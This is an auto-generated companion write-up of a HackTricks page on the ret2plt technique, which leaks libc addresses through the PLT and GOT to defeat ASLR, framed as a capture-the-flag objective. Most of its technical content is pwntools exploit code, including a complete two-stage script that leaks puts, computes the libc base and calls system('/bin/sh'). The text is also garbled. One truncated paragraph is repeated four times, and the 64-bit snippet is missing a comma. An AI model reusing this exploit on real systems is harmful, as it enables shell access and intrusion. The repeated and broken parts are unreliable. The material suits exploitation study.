# Ret2plt

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-36B36C8698F4A91D`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/common-binary-protections-and-bypasses/aslr/ret2plt.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/common-binary-protections-and-bypasses/aslr/ret2plt.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table). This is because by the time puts prints the GOT entry of puts, this entry will contain the exact address of puts in memory. Also note how the address of main is used in the exploit so when puts ends i

## Concept

The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table). This is because by the time puts prints the GOT entry of puts, this entry will contain the exact address of puts in memory. Also note how the address of main is used in the exploit so when puts ends i

## Objective

Reproduce the documented solution for Ret2plt and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Basic Information (command 2)

## Tools

python, pwntools

## Phases

### analysis: Basic Information

The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table).

```python
# 32-bit ret2plt
payload = flat(
    b'A' * padding,
    elf.plt['puts'],
    elf.symbols['main'],
    elf.got['puts']
)

# 64-bit
payload = flat(
    b'A' * padding,
    POP_RDI,
    elf.got['puts']
    elf.plt['puts'],
    elf.symbols['main']
)
```

### analysis: Basic Information (command 2)

The goal of this technique would be to leak an address from a function from the PLT to be able to bypass ASLR. This is because if, for example, you leak the address of the function puts from the libc, you can then calculate where is the base of libc and calculate offsets to access other functions such as system. This can be done with a pwntools payload such as (from here): Note how puts (using the address from the PLT) is called with the address of puts located in the GOT (Global Offset Table).

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
libc = elf.libc
p = process()

p.recvline()

payload = flat(
    'A' * 32,
    elf.plt['puts'],
    elf.sym['main'],
    elf.got['puts']
)

p.sendline(payload)

puts_leak = u32(p.recv(4))
p.recvlines(2)

libc.address = puts_leak - libc.sym['puts']
log.success(f'LIBC base: {hex(libc.address)}')

payload = flat(
    'A' * 32,
    libc.sym['system'],
    libc.sym['exit'],
    next(libc.search(b'/bin/sh\x00'))
)

p.sendline(payload)

p.interactive()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/common-binary-protections-and-bypasses/aslr/ret2plt.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/common-binary-protections-and-bypasses/aslr/ret2plt.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
